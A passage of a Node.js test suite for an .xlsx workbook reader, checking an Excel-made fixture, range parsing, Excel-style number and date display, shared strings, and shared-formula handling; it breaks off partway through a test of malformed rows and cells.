"use strict";
// xlsx.js: reading and writing .xlsx workbooks. Expected values come from three places that
// do not depend on the code under test: the file written by real Excel (test/fixtures/
// office-sample.xlsx, whose cells are described below and were checked against what Excel
// itself reports for it), hand-written packages built here with writeZip and string XML, and
// facts established by opening what the writer makes in Excel (noted where they matter).

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs");
const path = require("path");
const zlib = require("zlib");
const { readZip, writeZip } = require("../zip");
const X = require("../xml");
const E = require("../xlsx");

const { readXlsx, buildXlsx, parseSheetsText, isXlsx, XlsxError, colName, colIndex, parseRange, LIMITS } = E;
const T = { timeout: 15000 };
const FIXTURE = path.join(__dirname, "fixtures", "office-sample.xlsx");

const NS = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const NS_R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const NS_PKG = "http://schemas.openxmlformats.org/package/2006/relationships";
const CT = "application/vnd.openxmlformats-officedocument.spreadsheetml.";
const REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";

// ---------- helpers ----------

const throwsX = (fn, re) => assert.throws(fn, (e) => {
  assert.ok(e instanceof XlsxError, "an XlsxError, not " + (e && e.constructor && e.constructor.name) + ": " + (e && e.message));
  if (re) assert.match(e.message, re);
  return true;
});

// A minimal workbook. sheets: [{ name, xml (the <sheetData> rows), state, attrs }]; opts.parts
// adds or replaces parts, opts.sst / opts.styles are the text of those parts.
function mini(sheets, opts = {}) {
  const parts = [];
  const wbDir = opts.wbDir || "xl";
  const rid = (i) => "rId" + (i + 1);
  const sheetPart = (i) => wbDir + "/worksheets/sheet" + (i + 1) + ".xml";
  parts.push({ name: "[Content_Types].xml", data: "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Default Extension=\"xml\" ContentType=\"application/xml\"/><Override PartName=\"/" + wbDir + "/workbook.xml\" ContentType=\"" + CT + "sheet.main+xml\"/></Types>" });
  parts.push({ name: "_rels/.rels", data: "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"rId1\" Type=\"" + REL + "officeDocument\" Target=\"" + (opts.rootTarget || wbDir + "/workbook.xml") + "\"/></Relationships>" });
  const p = opts.prefix || "";
  const q = p ? p + ":" : "";
  parts.push({
    name: wbDir + "/workbook.xml",
    data: "<" + q + "workbook xmlns" + (p ? ":" + p : "") + "=\"" + (opts.ns || NS) + "\" xmlns:r=\"" + (opts.nsR || NS_R) + "\">" +
      (opts.date1904 ? "<" + q + "workbookPr date1904=\"1\"/>" : "") +
      "<" + q + "sheets>" + sheets.map((s, i) => "<" + q + "sheet name=\"" + X.escape(s.name) + "\" sheetId=\"" + (i + 1) + "\"" + (s.state ? " state=\"" + s.state + "\"" : "") + " r:id=\"" + rid(i) + "\"/>").join("") + "</" + q + "sheets></" + q + "workbook>",
  });
  const typeOf = (s) => s.type || "worksheet";
  parts.push({
    name: wbDir + "/_rels/workbook.xml.rels",
    data: "<Relationships xmlns=\"" + NS_PKG + "\">" + sheets.map((s, i) => "<Relationship Id=\"" + rid(i) + "\" Type=\"" + (opts.relBase || REL) + typeOf(s) + "\" Target=\"" + (s.target || "worksheets/sheet" + (i + 1) + ".xml") + "\"/>").join("") +
      (opts.sst !== undefined ? "<Relationship Id=\"rIdS\" Type=\"" + REL + "sharedStrings\" Target=\"sharedStrings.xml\"/>" : "") +
      (opts.styles !== undefined ? "<Relationship Id=\"rIdT\" Type=\"" + REL + "styles\" Target=\"styles.xml\"/>" : "") + "</Relationships>",
  });
  sheets.forEach((s, i) => {
    if (s.part === false) return;
    parts.push({ name: s.partName || sheetPart(i), data: s.full || ("<" + q + "worksheet xmlns" + (p ? ":" + p : "") + "=\"" + (opts.ns || NS) + "\">" + (s.head || "") + "<" + q + "sheetData>" + (s.xml || "") + "</" + q + "sheetData>" + (s.tail || "") + "</" + q + "worksheet>") });
  });
  if (opts.sst !== undefined) parts.push({ name: wbDir + "/sharedStrings.xml", data: opts.sst });
  if (opts.styles !== undefined) parts.push({ name: wbDir + "/styles.xml", data: opts.styles });
  for (const [name, data] of Object.entries(opts.parts || {})) {
    const k = parts.findIndex((x) => x.name === name);
    if (k >= 0) parts[k] = { name, data }; else parts.push({ name, data });
  }
  return writeZip(parts);
}

const sst = (...items) => "<sst xmlns=\"" + NS + "\">" + items.map((t) => "<si><t>" + X.escape(t) + "</t></si>").join("") + "</sst>";
const numFmts = (fmts, xfs) => "<styleSheet xmlns=\"" + NS + "\">" + (fmts.length ? "<numFmts count=\"" + fmts.length + "\">" + fmts.map(([id, code]) => "<numFmt numFmtId=\"" + id + "\" formatCode=\"" + X.escape(code) + "\"/>").join("") + "</numFmts>" : "") +
  "<cellXfs count=\"" + xfs.length + "\">" + xfs.map((id) => "<xf numFmtId=\"" + id + "\"/>").join("") + "</cellXfs></styleSheet>";

// The text of a result's first sheet, one entry per line: "row: text".
const lines = (res, k = 0) => res.selected[k].lines.map((l) => l.row + ": " + l.text);
const text = (buf, opts) => lines(readXlsx(buf, opts));
const cellText = (xml, opts) => {
  const res = readXlsx(mini([{ name: "S", xml }], opts && opts.book), opts && opts.read);
  return res.selected[0].lines.map((l) => l.text).join("|");
};

// ---------- the file Excel wrote ----------

test("the fixture written by Excel: sheets, used ranges, states", T, () => {
  const res = readXlsx(fs.readFileSync(FIXTURE));
  assert.deepEqual(res.sheets, [
    { index: 1, name: "Data", state: "visible", used: "A1:F10", rows: 10, cols: 6 },
    { index: 2, name: "Résumé & Co", state: "visible", used: "B3:D5", rows: 3, cols: 3 },
    { index: 3, name: "Hidden", state: "hidden", used: "A1", rows: 1, cols: 1 },
  ]);
  assert.equal(res.date1904, false);
  assert.deepEqual(res.selected.map((s) => s.name), ["Data", "Résumé & Co"], "hidden sheets are listed but not read unless asked for");
  assert.ok(res.notes.some((n) => /Sheet "Hidden" is hidden/.test(n)));
});

test("the fixture: every cell of Data as Excel reports it", T, () => {
  const res = readXlsx(fs.readFileSync(FIXTURE), { sheet: "Data", formulas: true });
  const s = res.selected[0];
  assert.equal(s.used, "A1:F10");
  assert.equal(s.range, "A1:F10");
  assert.equal(s.firstCol, "A");
  assert.equal(s.lastCol, "F");
  assert.equal(s.truncated, null);
  const got = s.lines.map((l) => l.row + ": " + l.text);
  // row 9 ends in a =NOW() cell: a time of day in the format h:mm:ss, whatever the clock said
  assert.match(got[8], /^9: Ünïcödé ✓ 日本語\t1234567890123\t1\.2345E-05\t\t\d\d:\d\d:\d\d(\.\d+)?$/);
  got[8] = "9: <now>";
  assert.deepEqual(got, [
    "1: Name\tQty\tPrice\tTotal\tDate\tDone",
    "2: Apple\t3\t1.25\t3.75\t2026-01-15\tTRUE",
    "3: Banana\t12\t0.5\t6\t2026-02-15\tFALSE",
    "4: Cherry\t100\t0.075\t7.5\t2026-03-15\tTRUE",
    "5: Sum\t\t\t17.25",
    "6: Merged title across three cells",
    "7: two\\nlines\t007\t#DIV/0!\t0.15",
    "8:   padded  ",
    "9: <now>",
    "10: A1\t=text starting with equals",
  ]);
  assert.deepEqual(s.merged, ["A6:C6"]);
  assert.deepEqual(s.formulas.map((f) => f.cell + " " + f.formula), [
    "D2 B2*C2", "E2 DATE(2026,1,15)", "D3 B3*C3", "E3 DATE(2026,2,15)", "D4 B4*C4", "E4 DATE(2026,3,15)", "D5 SUM(D2:D4)", "C7 1/0", "E9 NOW()",
  ]);
  assert.deepEqual(s.formulas.slice(0, 3).map((f) => f.value), ["3.75", "2026-01-15", "6"]);
});

test("the fixture: the sparse sheet starts at B3, and the hidden one is read when asked for", T, () => {
  const buf = fs.readFileSync(FIXTURE);
  const r = readXlsx(buf, { sheet: "résumé & co" }).selected[0];
  assert.equal(r.range, "B3:D5");
  assert.equal(r.firstCol, "B");
  assert.deepEqual(r.lines, [{ row: 3, text: "sparse: starts at B3" }, { row: 5, text: "\t\t42" }]);
  for (const sel of ["Hidden", "hidden", 3, "3"]) {
    const h = readXlsx(buf, { sheet: sel });
    assert.deepEqual(h.selected.map((s) => s.name), ["Hidden"]);
    assert.deepEqual(h.selected[0].lines, [{ row: 1, text: "secret" }]);
  }
  assert.deepEqual(readXlsx(buf, { sheet: 2 }).selected.map((s) => s.name), ["Résumé & Co"]);
  throwsX(() => readXlsx(buf, { sheet: "Nope" }), /no sheet "Nope".*"Data".*"Résumé & Co".*"Hidden" \(hidden\)/);
  throwsX(() => readXlsx(buf, { sheet: 9 }), /no sheet "9"/);
});

test("the fixture: ranges", T, () => {
  const buf = fs.readFileSync(FIXTURE);
  const at = (range, sheet = "Data") => readXlsx(buf, { sheet, range }).selected[0];
  assert.deepEqual(at("A1:D3").lines.map((l) => l.text), ["Name\tQty\tPrice\tTotal", "Apple\t3\t1.25\t3.75", "Banana\t12\t0.5\t6"]);
  assert.equal(at("A1:D3").range, "A1:D3");
  assert.deepEqual(at("B3").lines, [{ row: 3, text: "12" }]);
  assert.equal(at("B3").range, "B3");
  assert.deepEqual(at("A:A").lines.map((l) => l.text).slice(0, 3), ["Name", "Apple", "Banana"]);
  assert.equal(at("A:C").lastCol, "C");
  assert.deepEqual(at("2:2").lines, [{ row: 2, text: "Apple\t3\t1.25\t3.75\t2026-01-15\tTRUE" }]);
  assert.deepEqual(at("8:10").lines.map((l) => l.row), [8, 9, 10]);
  assert.deepEqual(at("C5:").lines.slice(0, 2), [{ row: 5, text: "\t17.25" }, { row: 7, text: "#DIV/0!\t0.15" }], "an open end runs to the used range; rows with nothing in the range are left out");
  assert.equal(at("C5:").range, "C5:F10");
  assert.deepEqual(at("E1:F2").lines.map((l) => l.text), ["Date\tDone", "2026-01-15\tTRUE"]);
  assert.deepEqual(at("A6:C6").merged, ["A6:C6"]);
  assert.deepEqual(at("A1:C3").merged, [], "a merged range that is not in the range is not listed");
  // nothing there
  const none = readXlsx(buf, { sheet: "Data", range: "H1:K5" });
  assert.equal(none.selected[0].range, null);
  assert.deepEqual(none.selected[0].lines, []);
  assert.ok(none.notes.some((n) => /no cells in the range H1:K5.*A1:F10/.test(n)));
  // a range applies to each sheet that is read
  const both = readXlsx(buf, { range: "B3:B3" });
  assert.deepEqual(both.selected.map((s) => s.lines.map((l) => l.text)), [["12"], ["sparse: starts at B3"]]);
  throwsX(() => readXlsx(buf, { range: "A1:ZZZZ9" }), /Cannot understand the range.*A1:D20/);
});

test("the fixture: maxRows and maxCols cut, and say how to get the rest", T, () => {
  const buf = fs.readFileSync(FIXTURE);
  const r = readXlsx(buf, { sheet: "Data", maxRows: 3 }).selected[0];
  assert.deepEqual(r.lines.map((l) => l.row), [1, 2, 3]);
  assert.equal(r.truncated.rows, true);
  assert.equal(r.truncated.cols, false);
  assert.match(r.truncated.message, /first 3 rows.*row 4.*A4:F10/);
  assert.equal(r.range, "A1:F3");
  const c = readXlsx(buf, { sheet: "Data", maxCols: 2, range: "A1:F3" }).selected[0];
  assert.deepEqual(c.lines.map((l) => l.text), ["Name\tQty", "Apple\t3", "Banana\t12"]);
  assert.equal(c.truncated.cols, true);
  assert.equal(c.lastCol, "B");
  assert.match(c.truncated.message, /2 columns.*column C/);
  throwsX(() => readXlsx(buf, { maxRows: 0 }), /maxRows/);
  throwsX(() => readXlsx(buf, { maxCols: "x" }), /maxCols/);
});

// ---------- columns and ranges ----------

test("colName and colIndex", T, () => {
  const pairs = [[1, "A"], [26, "Z"], [27, "AA"], [28, "AB"], [52, "AZ"], [53, "BA"], [702, "ZZ"], [703, "AAA"], [16384, "XFD"]];
  for (const [n, s] of pairs) {
    assert.equal(colName(n), s);
    assert.equal(colIndex(s), n);
  }
  assert.equal(colIndex("ab"), 28);
  for (const bad of [0, -1, 16385, 1.5, NaN, "3"]) throwsX(() => colName(bad), /XFD/);
  for (const bad of ["", "A1", "XFE", "AAAA", "1", null]) throwsX(() => colIndex(bad), /column/i);
});

test("parseRange: the forms, open ends, and the errors", T, () => {
  const I = Infinity;
  assert.deepEqual(parseRange("A1:D20"), { r1: 1, c1: 1, r2: 20, c2: 4 });
  assert.deepEqual(parseRange("B3"), { r1: 3, c1: 2, r2: 3, c2: 2 });
  assert.deepEqual(parseRange("A:C"), { r1: 0, c1: 1, r2: I, c2: 3 });
  assert.deepEqual(parseRange("2:10"), { r1: 2, c1: 0, r2: 10, c2: I });
  assert.deepEqual(parseRange("C5:"), { r1: 5, c1: 3, r2: I, c2: I });
  assert.deepEqual(parseRange(":D20"), { r1: 0, c1: 0, r2: 20, c2: 4 });
  assert.deepEqual(parseRange("$B$2:$D$4"), { r1: 2, c1: 2, r2: 4, c2: 4 });
  assert.deepEqual(parseRange(" a1:b2 "), { r1: 1, c1: 1, r2: 2, c2: 2 });
  assert.deepEqual(parseRange("D4:A1"), { r1: 1, c1: 1, r2: 4, c2: 4 }, "a range written backwards is turned round");
  assert.deepEqual(parseRange("B"), { r1: 0, c1: 2, r2: I, c2: 2 });
  assert.deepEqual(parseRange("7"), { r1: 7, c1: 0, r2: 7, c2: I });
  assert.deepEqual(parseRange("XFD1048576"), { r1: 1048576, c1: 16384, r2: 1048576, c2: 16384 });
  for (const bad of ["", ":", "A1:B2:C3", "A0", "ZZZ1", "XFE1", "A1048577", "hello", "A-1", "1A", null, 5, undefined]) {
    throwsX(() => parseRange(bad), /range|outside/);
  }
  throwsX(() => parseRange("nonsense"), /A1:D20.*B3.*A:C.*2:10/);
});

test("isXlsx is the ZIP signature test", T, () => {
  assert.equal(isXlsx(buildXlsx("a")), true);
  assert.equal(isXlsx(Buffer.from("hello")), false);
  assert.equal(isXlsx(Buffer.alloc(0)), false);
  assert.equal(isXlsx("PK\u0003\u0004"), false);
});

// ---------- how a cell is shown ----------

const row1 = (cells, opts) => cellText("<row r=\"1\">" + cells + "</row>", opts);

test("numbers are shown like Excel's General: whole numbers exact, 15 digits, exponents", T, () => {
  const num = (v) => row1("<c r=\"A1\"><v>" + v + "</v></c>");
  assert.equal(num("42"), "42");
  assert.equal(num("-17"), "-17");
  assert.equal(num("0"), "0");
  assert.equal(num("-0"), "0");
  assert.equal(num("1.25"), "1.25");
  assert.equal(num("0.30000000000000004"), "0.3", "no floating-point noise");
  assert.equal(num("7.4999999999999997E-2"), "0.075");
  assert.equal(num("1234567890123"), "1234567890123");
  assert.equal(num("999999999999999"), "999999999999999");
  assert.equal(num("1E+15"), "1E+15");
  assert.equal(num("123456789012345678"), "1.23456789012346E+17");
  assert.equal(num("1.2345E-5"), "1.2345E-05");
  assert.equal(num("0.0001234"), "0.0001234");
  assert.equal(num("0.00001"), "1E-05");
  assert.equal(num("1E-300"), "1E-300");
  assert.equal(num("1E+300"), "1E+300");
  assert.equal(num("-2.5E+20"), "-2.5E+20");
  assert.equal(num("0.12345678901234568"), "0.123456789012346");
  assert.equal(num("3.14159265358979323846"), "3.14159265358979");
  assert.equal(num("100000"), "100000");
  assert.equal(num("123456.789"), "123456.789");
  assert.equal(num("0.99999999999999999"), "1");
  assert.equal(num("not a number"), "not a number", "an unreadable value is shown as it is");
  assert.equal(row1("<c r=\"A1\" t=\"n\"><v> </v></c>"), "", "a blank value is an empty cell");
});

test("booleans, errors, text types and line breaks", T, () => {
  assert.equal(row1("<c r=\"A1\" t=\"b\"><v>1</v></c><c r=\"B1\" t=\"b\"><v>0</v></c>"), "TRUE\tFALSE");
  assert.equal(row1("<c r=\"A1\" t=\"e\"><v>#DIV/0!</v></c><c r=\"B1\" t=\"e\"><v>#N/A</v></c><c r=\"C1\" t=\"e\"><v>#REF!</v></c>"), "#DIV/0!\t#N/A\t#REF!");
  assert.equal(row1("<c r=\"A1\" t=\"str\"><f>A2</f><v>from a formula</v></c>"), "from a formula");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><t>inline</t></is></c>"), "inline");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><r><t>rich </t></r><r><rPr><b/></rPr><t>text</t></r><rPh sb=\"0\" eb=\"1\"><t>PHONETIC</t></rPh></is></c>"), "rich text", "runs are joined, phonetic runs ignored");
  assert.equal(row1("<c r=\"A1\" t=\"d\"><v>2026-01-15T08:00:00Z</v></c>"), "2026-01-15T08:00:00Z", "t=\"d\" is passed through");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><t>a\nb\tc\r\nd</t></is></c>"), "a\\nb\\tc\\nd");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><t>x_x000D_y_x0041_z_x005F_x0041_</t></is></c>"), "xyAz_x0041_", "Excel's _xHHHH_ escapes are decoded; a carriage return is dropped");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><t xml:space=\"preserve\">  keep  </t></is></c>"), "  keep  ");
  assert.equal(row1("<c r=\"A1\" t=\"inlineStr\"><is><t></t></is></c><c r=\"B1\"><v>1</v></c>"), "1", "an empty inline string holds nothing, so the sheet starts at B");
  assert.equal(row1("<c r=\"A1\" t=\"str\"><f>\"x\"&amp;\"y\"</f></c>", { read: { formulas: true } }), "=\"x\"&\"y\"", "a text formula with no result shows its formula");
});

test("shared strings: rich text, phonetic runs, indexes out of range, no table at all", T, () => {
  const table = "<sst xmlns=\"" + NS + "\"><si><t>zero</t></si><si><r><t>one </t></r><r><rPr><i/></rPr><t>two</t></r><rPh sb=\"0\" eb=\"1\"><t>hidden</t></rPh></si><si/><si><t xml:space=\"preserve\"> sp </t></si></sst>";
  const o = { book: { sst: table } };
  assert.equal(row1("<c r=\"A1\" t=\"s\"><v>0</v></c><c r=\"B1\" t=\"s\"><v>1</v></c><c r=\"C1\" t=\"s\"><v>3</v></c><c r=\"D1\" t=\"s\"><v>9</v></c><c r=\"E1\" t=\"s\"><v>x</v></c><c r=\"F1\" t=\"s\"><v>-1</v></c><c r=\"G1\"><v>1</v></c>", o), "zero\tone two\t sp \t\t\t\t1");
  assert.equal(row1("<c r=\"A1\" t=\"s\"><v>2</v></c><c r=\"B1\"><v>5</v></c>", o), "\t5", "an empty shared string is an empty cell");
  assert.equal(row1("<c r=\"A1\" t=\"s\"><v>0</v></c><c r=\"B1\"><v>2</v></c>"), "\t2", "a workbook without a string table: the text cells are empty");
});

test("number formats: dates, times, and what is not a date", T, () => {
  // a serial and the format it is shown in; 46037.35197916667 is 2026-01-15 08:26:51
  const S = 46037.35197916667;
  const cases = [
    ["yyyy-mm-dd", "2026-01-15"], ["yyyy\\-mm\\-dd", "2026-01-15"], ["dd/mm/yyyy", "2026-01-15"], ["d-mmm-yy", "2026-01-15"], ["mmmm d, yyyy", "2026-01-15"],
    ["dddd", "2026-01-15"], ["mmm", "2026-01-15"], ["m", "2026-01-15"], ["yy", "2026-01-15"], ["yyyy\"年\"m\"月\"d\"日\"", "2026-01-15"],
    ["[$-409]d-mmm-yy", "2026-01-15"], ["[$-F800]dddd\\,\\ mmmm\\ dd\\,\\ yyyy", "2026-01-15"], ["dd/mm/yy;@", "2026-01-15"], ["[Red]yyyy-mm-dd", "2026-01-15"],
    ["_(yyyy_)", "2026-01-15"],
    ["yyyy-mm-dd hh:mm:ss", "2026-01-15T08:26:51"], ["m/d/yyyy h:mm AM/PM", "2026-01-15T08:26:51"], ["yyyy-mm-dd\\Thh:mm", "2026-01-15T08:26:51"],
    ["h:mm:ss", "08:26:51"], ["h:mm", "08:26:51"], ["hh:mm:ss AM/PM", "08:26:51"], ["mm:ss", "08:26:51"], ["m:ss", "08:26:51"], ["h", "08:26:51"], ["s", "08:26:51"],
    ["[h]:mm:ss", "1104896:26:51"], ["[mm]:ss", "66293786:51"], ["[ss]", "3977627211"],
    ["General", "46037.3519791667"], ["0", "46037.3519791667"], ["0.00", "46037.3519791667"], ["#,##0", "46037.3519791667"], ["0.0E+00", "46037.3519791667"],
    ["0%", "46037.3519791667"], ["@", "46037.3519791667"], ["\"d\"0", "46037.3519791667"], ["0\\ \\d", "46037.3519791667"], ["0 \"min\"", "46037.3519791667"],
    ["[Red]0.00", "46037.3519791667"], ["#,##0.00_);[Red](#,##0.00)", "46037.3519791667"], ["\"yyyy\"", "46037.3519791667"], ["_(* #,##0_)", "46037.3519791667"],
  ];
  const fmts = cases.map((c, i) => [164 + i, c[0]]);
  const styles = numFmts(fmts, [0, ...fmts.map((f) => f[0])]);
  const cells = cases.map((c, i) => "<c r=\"" + colName(i + 1) + "1\" s=\"" + (i + 1) + "\"><v>" + S + "</v></c>").join("");
  const got = row1(cells, { book: { styles } }).split("\t");
  cases.forEach((c, i) => assert.equal(got[i], c[1], "format " + JSON.stringify(c[0])));
});

test("built-in number format ids 14-22, 27-36, 45-47 and 50-58 are dates and times", T, () => {
  const ids = [[14, "d"], [15, "d"], [16, "d"], [17, "d"], [18, "t"], [19, "t"], [20, "t"], [21, "t"], [22, "dt"], [27, "d"], [30, "d"], [31, "d"], [36, "d"], [45, "t"], [46, "t"], [47, "t"], [50, "d"], [58, "d"],
    [0, "n"], [1, "n"], [2, "n"], [9, "n"], [10, "n"], [11, "n"], [12, "n"], [13, "n"], [37, "n"], [39, "n"], [44, "n"], [48, "n"], [49, "n"]];
  const styles = numFmts([], [0, ...ids.map((p) => p[0])]);
  const cells = ids.map((p, i) => "<c r=\"" + colName(i + 1) + "1\" s=\"" + (i + 1) + "\"><v>46037.35197916667</v></c>").join("");
  const got = row1(cells, { book: { styles } }).split("\t");
  ids.forEach(([id, kind], i) => {
    const want = { d: "2026-01-15", t: id === 46 ? "1104896:26:51" : "08:26:51", dt: "2026-01-15T08:26:51", n: "46037.3519791667" }[kind];
    assert.equal(got[i], want, "format id " + id);
  });
});

test("dates: serial 60, the 1900 shift, 1904 workbooks, the ends, and numbers that are no date", T, () => {
  const styles = numFmts([], [0, 14, 22]);
  const d = (v, s = 1, opts = {}) => row1("<c r=\"A1\" s=\"" + s + "\"><v>" + v + "</v></c>", { book: Object.assign({ styles }, opts) });
  assert.equal(d(1), "1900-01-01");
  assert.equal(d(59), "1900-02-28");
  assert.equal(d(60), "1900-02-29", "the day Excel invented");
  assert.equal(d(61), "1900-03-01");
  assert.equal(d(25569), "1970-01-01");
  assert.equal(d(36526), "2000-01-01");
  assert.equal(d(46365), "2026-12-09");
  assert.equal(d(2958465), "9999-12-31");
  assert.equal(d(2958466), "2958466", "past the last day: the number");
  assert.equal(d(0), "0", "0 in a date format is no date");
  assert.equal(d(-5), "-5");
  assert.equal(d(0.5, 2), "12:00:00", "a time of day in a date-and-time format: day 0 is no date, so only the time");
  assert.equal(d(0.5, 1), "0.5", "a time of day in a date-only format is no date");
  assert.equal(d(46037.5, 2), "2026-01-15T12:00:00");
  assert.equal(d(46037.35197916667, 2), "2026-01-15T08:26:51", "rounded to the millisecond: no fraction");
  assert.equal(d(46037.35198, 2), "2026-01-15T08:26:51.072", "a real fraction of a second is kept");
  assert.equal(d(46037.5000115740741, 2), "2026-01-15T12:00:01");
  assert.equal(d(46037.500005787, 2), "2026-01-15T12:00:00.5", "a fraction is shown only when there is one");
  assert.equal(d(46037.9999999999999, 1), "2026-01-16", "a value that rounds up to the next midnight");
  // the 1904 system: serial 0 is 1904-01-01, there is no 1900-02-29
  assert.equal(d(0, 1, { date1904: true }), "1904-01-01");
  assert.equal(d(1461, 1, { date1904: true }), "1908-01-01", "four years after the epoch is 1461 days");
  assert.equal(d(46037 - 1462, 1, { date1904: true }), "2026-01-15");
  assert.equal(d(60, 1, { date1904: true }), "1904-03-01");
  const res = readXlsx(mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><v>1</v></c></row>" }], { date1904: true }));
  assert.equal(res.date1904, true);
});

test("formula cells show their saved result, or =formula when the file holds none", T, () => {
  const xml = "<row r=\"1\"><c r=\"A1\"><f>1+1</f><v>2</v></c><c r=\"B1\"><f>SUM(A1:A3)</f></c><c r=\"C1\" t=\"str\"><f>\"x\"&amp;\"y\"</f></c><c r=\"D1\"><f t=\"array\" ref=\"D1:D2\">TRANSPOSE(A1:B1)</f><v>7</v></c><c r=\"E1\"><f t=\"dataTable\" ref=\"E1\" dt2D=\"1\" r1=\"A1\"/><v>9</v></c><c r=\"F1\"><f>_xlfn.IFS(A1&gt;0,1)</f></c></row>";
  const res = readXlsx(mini([{ name: "S", xml }]), { formulas: true });
  assert.equal(res.selected[0].lines[0].text, "2\t=SUM(A1:A3)\t=\"x\"&\"y\"\t7\t9\t=IFS(A1>0,1)");
  assert.deepEqual(res.selected[0].formulas.map((f) => [f.cell, f.formula, f.value]), [
    ["A1", "1+1", "2"], ["B1", "SUM(A1:A3)", ""], ["C1", "\"x\"&\"y\"", ""], ["D1", "TRANSPOSE(A1:B1)", "7"], ["F1", "IFS(A1>0,1)", ""],
  ]);
  assert.ok(res.notes.some((n) => /3 formula cells have no saved result/.test(n)), res.notes.join("|"));
  const plain = readXlsx(mini([{ name: "S", xml }]));
  assert.equal(plain.selected[0].formulas, undefined, "no formulas unless asked for");
});

test("shared formulas: dependents get their own formula, with the references moved", T, () => {
  const xml =
    "<row r=\"2\"><c r=\"D2\"><f t=\"shared\" ref=\"D2:D4\" si=\"0\">B2*C2+$A$1+Sheet2!A1+'My Sheet'!B2+SUM(A:A)+3:3+\"B2\"+LOG10(A1)</f><v>1</v></c></row>" +
    "<row r=\"3\"><c r=\"D3\"><f t=\"shared\" si=\"0\"/><v>2</v></c></row>" +
    "<row r=\"4\"><c r=\"D4\"><f t=\"shared\" si=\"0\"/><v>3</v></c><c r=\"E4\"><f t=\"shared\" si=\"1\">A4+1</f></c><c r=\"F4\"><f t=\"shared\" si=\"1\"/></c></row>";
  const res = readXlsx(mini([{ name: "S", xml }]), { formulas: true });
  const f = Object.fromEntries(res.selected[0].formulas.map((x) => [x.cell, x.formula]));
  assert.equal(f.D2, "B2*C2+$A$1+Sheet2!A1+'My Sheet'!B2+SUM(A:A)+3:3+\"B2\"+LOG10(A1)");
  assert.equal(f.D3, "B3*C3+$A$1+Sheet2!A2+'My Sheet'!B3+SUM(A:A)+4:4+\"B2\"+LOG10(A2)");
  assert.equal(f.D4, "B4*C4+$A$1+Sheet2!A3+'My Sheet'!B4+SUM(A:A)+5:5+\"B2\"+LOG10(A3)");
  assert.equal(f.F4, "B4+1", "moved one column to the right");
  // a range that starts below the master still resolves it
  const part = readXlsx(mini([{ name: "S", xml }]), { formulas: true, range: "D4:D4" });
  assert.equal(part.selected[0].formulas[0].formula, "B4*C4+$A$1+Sheet2!A3+'My Sheet'!B4+SUM(A:A)+5:5+\"B2\"+LOG10(A3)");
  // a column reference moves with the cell
  const cols = readXlsx(mini([{ name: "S", xml: "<row r=\"1\"><c r=\"A1\"><f t=\"shared\" ref=\"A1:C1\" si=\"0\">A:A+$B:B+C1:D1</f></c><c r=\"C1\"><f t=\"shared\" si=\"0\"/></c></row>" }]), { formulas: true });
  assert.equal(cols.selected[0].formulas[1].formula, "C:C+$B:D+E1:F1", "$B:B is a fixed start and a moving end");
  // off the sheet: #REF!
  const off = readXlsx(mini([{ name: "S", xml: "<row r=\"2\"><c r=\"A2\"><f t=\"shared\" ref=\"A2:A3\" si=\"0\">A1</f></c></row><row r=\"1\"><c r=\"B1\"><f t=\"shared\" si=\"0\"/></c></row>" }]), { formulas: true });
  assert.equal(off.selected[0].formulas.find((x) => x.cell === "B1").formula, "B0".replace("B0", "#REF!"));
});

test("a shared formula that cannot be moved safely is listed as such, never as wrong text", T, () => {
  const xml = "<row r=\"1\"><c r=\"A1\"><f t=\"shared\" ref=\"A1:A2\" si=\"0\">Table1[Col]+1</f><v>1</v></c></row><row r=\"2\"><c r=\"A2\"><f t=\"shared\" si=\"0\"/><v>2</v></c></row>" +
    "<row r=\"3\"><c r=\"A3\"><f t=\"shared\" si=\"7\"/><v>3</v></c></row>";
  const f = readXlsx(mini([{ name: "S", xml }]), { formulas: true }).selected[0].formulas;
  assert.equal(f[1].formula, "(shared, see A1)");
  assert.match(f[2].formula, /^\(shared formula/);
});

// ---------- hand-written packages: other generators' conventions ----------

test("a prefixed namespace (x:) and a strict-OOXML package", T, () => {
  const prefixed = "<x:row r=\"1\"><x:c r=\"A1\" t=\"inlineStr\"><x:is><x:t>pre</x:t></x:is></x:c><x:c r=\"B1\"><x:v>5</x:v></x:c></x:row>";
  assert.deepEqual(text(mini([{ name: "S", xml: prefixed }], { prefix: "x" })), ["1: pre\t5"]);
  const strictNs = "http://purl.oclc.org/ooxml/spreadsheetml/main";
  const strictRel = "http://purl.oclc.org/ooxml/officeDocument/relationships/";
  const strict = mini([{ name: "Strict", xml: "<row r=\"1\"><c r=\"A1\" t=\"d\"><v>2026-01-15T00:00:00.000</v></c><c r=\"B1\" t=\"n\"><v>2</v></c></row>" }], { ns: strictNs, nsR: "http://purl.oclc.org/ooxml/officeDocument/relationships", relBase: strictRel, parts: {
    "_rels/.rels": "<Relationships xmlns=\"" + NS_PKG + "\"><Relationship Id=\"rId1\" Type=\"" + strictRel + "officeDocument\" Target=\"xl/workbook.xml\"/></Relationships>",
  } });
  assert.deepEqual(text(strict), ["1: 2026-01-15T00:00:00.000\t2"]);
});

test("cells without r, rows without r, rows out of order, duplicate cells, a bad style", T, () => {
  const xml =
    "<row><c t=\"inlineStr\"><is><t>a</t></is></c><c t=\"inlineStr\"><is><t>b</t></is></c></row>" +   // row 1: A1, B1 by position
    "<row><c><v>3</v></c><c r=\"D2\"><v>4</v></c><c><v>5</v></c></row>" +                               // row 2: A2, D2, E2
    "<row r=\"9\"><c r=\"A9\"><v>9</v></c></row>" +
    "<row r=\"5\"><c r=\"B5\" s=\"99\"><v>1</v></c><c r=\"B5\"><v>2</v></c></row>" +                    // out of order, and B5 twice: the last wins
    "<row r=\"6\"><c r=\"A6\" s=\"-3\"><v>6</v></c><c r=\"zz\"><v>7</v></c><c r=\"\"><v>8</v></c></row>";
  const res = readXlsx(mini([{ name: "S", xml }], { styles: numFmts([], [0, 14]) }));
